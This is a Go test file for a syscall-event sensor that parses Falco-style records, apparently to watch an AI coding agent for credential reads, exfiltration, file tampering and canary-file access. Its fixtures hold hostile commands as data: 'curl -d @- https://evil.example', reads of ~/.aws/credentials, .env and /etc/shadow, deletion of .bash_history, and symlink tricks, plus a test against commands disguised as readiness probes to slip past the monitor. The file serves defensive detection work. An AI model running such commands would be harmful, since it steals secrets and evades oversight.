package sensor

import (
	"testing"
	"time"
)

func parse(t *testing.T, line string) Event {
	t.Helper()
	e, ok := Parse(line)
	if !ok {
		t.Fatalf("not parsed: %s", line)
	}
	return e
}

func TestExec(t *testing.T) {
	e := parse(t, `{"rule":"dtx_exec","time":"2027-02-01T10:00:00.123456789Z","output_fields":{"proc.pid":412,"proc.ppid":400,"proc.exepath":"/usr/bin/curl","proc.cmdline":"curl -d @- https://evil.example","proc.cwd":"/home/dev/project","user.name":"dev","proc.pname":"bash","proc.aname[2]":"node","proc.aname[3]":"claude"}}`)
	if e.Type != "exec" || e.Actor["process"] != "curl" || e.Actor["pid"] != int64(412) || e.Actor["cmdline"] != "curl -d @- https://evil.example" ||
		e.Actor["parent"] != "bash" || e.Actor["user"] != "dev" || e.Target["path"] != "/usr/bin/curl" {
		t.Fatalf("event = %+v", e)
	}
	if !e.Time.Equal(time.Date(2027, 2, 1, 10, 0, 0, 123456789, time.UTC)) {
		t.Fatalf("time = %v", e.Time)
	}
	if e.Actor["ancestors"] != "bash < node < claude" {
		t.Fatalf("ancestors = %v", e.Actor["ancestors"])
	}
}

func TestFileReadAndWrite(t *testing.T) {
	r := parse(t, `{"rule":"dtx_file_read","time":"2027-02-01T10:00:00Z","output_fields":{"proc.pid":5,"proc.exepath":"/usr/bin/cat","fd.name":"/home/dev/.aws/credentials","proc.cmdline":"cat /home/dev/.aws/credentials","proc.pname":"bash"}}`)
	if r.Type != "file_read" || r.Target["path"] != "/home/dev/.aws/credentials" || r.Actor["process"] != "cat" {
		t.Fatalf("event = %+v", r)
	}
	w := parse(t, `{"rule":"dtx_file_write","time":"2027-02-01T10:00:00Z","output_fields":{"proc.pid":5,"proc.exepath":"/usr/bin/bash","fd.name":"/home/dev/.bashrc","evt.arg.flags":"O_APPEND|O_WRONLY"}}`)
	if w.Type != "file_write" || w.Target["path"] != "/home/dev/.bashrc" || w.Data["flags"] != "O_APPEND|O_WRONLY" {
		t.Fatalf("event = %+v", w)
	}
}

func TestConnectUsesTheSocketTupleOrFallsBackToTheArguments(t *testing.T) {
	ok := parse(t, `{"rule":"dtx_connect","time":"2027-02-01T10:00:00Z","output_fields":{"proc.pid":5,"proc.exepath":"/usr/bin/curl","fd.sip":"10.77.0.1","fd.sport":443,"fd.l4proto":"tcp","evt.res":"EINPROGRESS"}}`)
	if ok.Type != "connect" || ok.Target["ip"] != "10.77.0.1" || ok.Target["port"] != int64(443) || ok.Target["proto"] != "tcp" || ok.Data["result"] != "EINPROGRESS" {
		t.Fatalf("event = %+v", ok)
	}
	failed := parse(t, `{"rule":"dtx_connect","time":"2027-02-01T10:00:00Z","output_fields":{"proc.pid":5,"proc.exepath":"/usr/bin/nc","fd.sip":null,"fd.sport":null,"fd.l4proto":"tcp","evt.res":"ENETUNREACH","evt.args":"res=-101(ENETUNREACH) tuple=0.0.0.0:0->172.16.0.10:3001 fd=3"}}`)
	if failed.Target["ip"] != "172.16.0.10" || failed.Target["port"] != int64(3001) {
		t.Fatalf("event = %+v", failed)
	}
	v6 := parse(t, `{"rule":"dtx_connect","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/nc","evt.args":"res=-101(ENETUNREACH) tuple=:::0->2a02:8086::1:443 fd=3"}}`)
	if v6.Target["ip"] != "2a02:8086::1" || v6.Target["port"] != int64(443) {
		t.Fatalf("event = %+v", v6)
	}
}

func TestDeleteRenameAndPrivilege(t *testing.T) {
	d := parse(t, `{"rule":"dtx_delete_rename","time":"2027-02-01T10:00:00Z","output_fields":{"proc.pid":5,"proc.exepath":"/usr/bin/mv","evt.type":"rename","evt.args":"res=0 oldpath=/tmp/x newpath=/home/dev/.bashrc"}}`)
	if d.Type != "delete_rename" || d.Target["path"] != "/home/dev/.bashrc" || d.Data["op"] != "rename" || d.Data["from"] != "/tmp/x" {
		t.Fatalf("event = %+v", d)
	}
	u := parse(t, `{"rule":"dtx_delete_rename","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/rm","evt.type":"unlinkat","evt.args":"res=0 dirfd=-100(AT_FDCWD) name=/home/dev/.bash_history flags=0"}}`)
	if u.Target["path"] != "/home/dev/.bash_history" || u.Data["op"] != "unlinkat" {
		t.Fatalf("event = %+v", u)
	}
	p := parse(t, `{"rule":"dtx_priv","time":"2027-02-01T10:00:00Z","output_fields":{"proc.pid":9,"proc.exepath":"/usr/bin/sudo","evt.type":"setuid","evt.args":"res=0 uid=0(root)","user.name":"dev","proc.cmdline":"sudo cat /etc/shadow"}}`)
	if p.Type != "priv" || p.Data["op"] != "setuid" || p.Actor["cmdline"] != "sudo cat /etc/shadow" || p.Target["path"] != "/usr/bin/sudo" {
		t.Fatalf("event = %+v", p)
	}
}

func TestDropsAndUnknownLines(t *testing.T) {
	d := parse(t, `{"rule":"Falco internal: syscall event drop","time":"2027-02-01T10:00:00Z","output_fields":{"n_drops":"1500","n_evts":"90000"}}`)
	if d.Type != "sensor_drop" || d.Data["drops"] != int64(1500) {
		t.Fatalf("event = %+v", d)
	}
	for _, l := range []string{"", "Falco initialized with configuration file", `{"rule":"something_else","output_fields":{}}`, `{"rule":`} {
		if _, ok := Parse(l); ok {
			t.Errorf("parsed %q", l)
		}
	}
}

func TestReadinessProbesAreRecognisedOnlyByTheRunsNonce(t *testing.T) {
	const nonce = "dtx-probe-5f1c0a9e77d24b61"
	exec := func(cmdline string) Event {
		return parse(t, `{"rule":"dtx_exec","time":"2027-02-01T10:00:00Z","output_fields":{"proc.pid":7,"proc.exepath":"/usr/bin/true","proc.cmdline":"`+cmdline+`"}}`)
	}
	if !IsProbe(exec("true "+nonce), nonce) {
		t.Fatal("probe not recognised")
	}
	for _, c := range []string{
		"true",
		"true dtx-sensor-ready",                 // the fixed marker older builds used
		"sh -c cat ~/.aws/credentials " + nonce, // the nonce as a trailing argument of something else
		"sh -c read x < .env dtx-sensor-ready",  // the same trick with the old marker
		"true " + nonce + " extra",
	} {
		if IsProbe(exec(c), nonce) {
			t.Errorf("%q taken for a probe", c)
		}
	}
	if IsProbe(exec("true "), "") {
		t.Fatal("without a nonce nothing is a probe")
	}
}

func TestFileEventsCarryTheIdentityOfTheFile(t *testing.T) {
	r := parse(t, `{"rule":"dtx_file_read","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/cat","fd.name":"/tmp/a/credentials","fd.ino":1337,"fd.dev":"19"}}`)
	if r.File != (FileID{Dev: 0x19, Ino: 1337}) || !r.File.Known() {
		t.Fatalf("file = %+v", r.File)
	}
	// The recorder writes the device number in hexadecimal. Read as decimal, a device such as
	// 1D would have no number at all and nothing on it could be told apart.
	h := parse(t, `{"rule":"dtx_file_read","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/cat","fd.name":"/tmp/q","fd.ino":2,"fd.dev":"1D"}}`)
	if h.File != (FileID{Dev: 0x1d, Ino: 2}) || !h.File.Known() {
		t.Fatalf("file on device 1D = %+v", h.File)
	}
	if _, leaked := r.Data["ino"]; leaked || r.Target["ino"] != nil {
		t.Fatal("the identity is for matching, not for the event log")
	}
	w := parse(t, `{"rule":"dtx_file_write","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/tee","fd.name":"/home/dev/x"}}`)
	if w.File.Known() {
		t.Fatalf("file = %+v", w.File)
	}
}

func TestLinksAreReportedByTheNameTheyCreate(t *testing.T) {
	s := parse(t, `{"rule":"dtx_delete_rename","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/ln","evt.type":"symlinkat","evt.args":"res=0 target=/home/dev/.aws linkdirfd=-100(AT_FDCWD) linkpath=a(/tmp/a)"}}`)
	if s.Target["path"] != "/tmp/a" || s.Data["from"] != "/home/dev/.aws" || s.Data["op"] != "symlinkat" {
		t.Fatalf("event = %+v", s)
	}
	l := parse(t, `{"rule":"dtx_delete_rename","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/ln","evt.type":"linkat","evt.args":"res=0 olddir=-100(AT_FDCWD) oldpath=/home/dev/.aws/credentials newdir=-100(AT_FDCWD) newpath=/home/dev/c flags=0"}}`)
	if l.Target["path"] != "/home/dev/c" || l.Data["from"] != "/home/dev/.aws/credentials" {
		t.Fatalf("event = %+v", l)
	}
}

func TestLongFieldsAreBounded(t *testing.T) {
	long := make([]byte, 50000)
	for i := range long {
		long[i] = 'a'
	}
	e := parse(t, `{"rule":"dtx_exec","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/bin/sh","proc.cmdline":"`+string(long)+`"}}`)
	if len(e.Actor["cmdline"].(string)) > 4100 {
		t.Fatalf("cmdline is %d bytes", len(e.Actor["cmdline"].(string)))
	}
}

func TestRelativeNamesAreReportedByTheirResolvedPath(t *testing.T) {
	// The recorder prints a relative argument followed by what it resolved to.
	u := parse(t, `{"rule":"dtx_delete_rename","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/rm","evt.type":"unlinkat","evt.args":"res=0 dirfd=5(<d>/home/dev/project/.git/hooks) name=pre-push.sample(/home/dev/project/.git/hooks/pre-push.sample) flags=0"}}`)
	if u.Target["path"] != "/home/dev/project/.git/hooks/pre-push.sample" {
		t.Fatalf("path = %q", u.Target["path"])
	}
	r := parse(t, `{"rule":"dtx_delete_rename","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/mv","evt.type":"renameat2","evt.args":"res=0 olddirfd=-100(AT_FDCWD) oldpath=a b(/home/dev/a b) newdirfd=-100(AT_FDCWD) newpath=.bashrc(/home/dev/.bashrc) flags=0"}}`)
	if r.Target["path"] != "/home/dev/.bashrc" || r.Data["from"] != "/home/dev/a b" {
		t.Fatalf("event = %+v", r)
	}
	// A name that merely contains parentheses is left alone.
	p := parse(t, `{"rule":"dtx_delete_rename","time":"2027-02-01T10:00:00Z","output_fields":{"proc.exepath":"/usr/bin/rm","evt.type":"unlink","evt.args":"res=0 path=/tmp/report (final).txt"}}`)
	if p.Target["path"] != "/tmp/report (final).txt" {
		t.Fatalf("path = %q", p.Target["path"])
	}
}

func TestPlantedFilesAreRecognisedByIdentityOnceLearnt(t *testing.T) {
	p := NewPlanted(map[string][]string{"/home/dev/.aws/credentials": {"c1", "c2"}, "/home/dev/.npmrc": {"c3"}})
	if cmd := p.LearnCommand(); len(cmd) != 6 || cmd[3] != LearnName || cmd[4] != "/home/dev/.aws/credentials" {
		t.Fatalf("command = %q", cmd)
	}
	read := func(path string, ino int64) Event {
		return Event{Type: "file_read", Target: map[string]any{"path": path}, File: FileID{Dev: 9, Ino: ino}}
	}
	// Before learning, a read of the planted path is tagged, but its identity is not kept:
	// outside the learning window the path may already be someone's link.
	e := read("/home/dev/.aws/credentials", 40)
	p.Tag(&e)
	if e.Data["canary_ids"] == nil || p.Unknown() != 2 {
		t.Fatalf("data %v, unknown %d", e.Data, p.Unknown())
	}
	p.Learning(true)
	for path, ino := range map[string]int64{"/home/dev/.aws/credentials": 41, "/home/dev/.npmrc": 42} {
		e := read(path, ino)
		p.Tag(&e)
	}
	p.Learning(false)
	if p.Unknown() != 0 {
		t.Fatalf("unknown = %d", p.Unknown())
	}
	other := read("/tmp/a/credentials", 41)
	p.Tag(&other)
	if ids, _ := other.Data["canary_ids"].([]string); len(ids) != 2 || other.Data["canary_path"] != "/home/dev/.aws/credentials" {
		t.Fatalf("data = %v", other.Data)
	}
	for _, e := range []Event{read("/tmp/x", 40), read("/tmp/y", 99), {Type: "file_read", Target: map[string]any{"path": "/tmp/z"}}} {
		p.Tag(&e)
		if e.Data["canary_ids"] != nil {
			t.Errorf("%v tagged: %v", e.Target, e.Data)
		}
	}
}
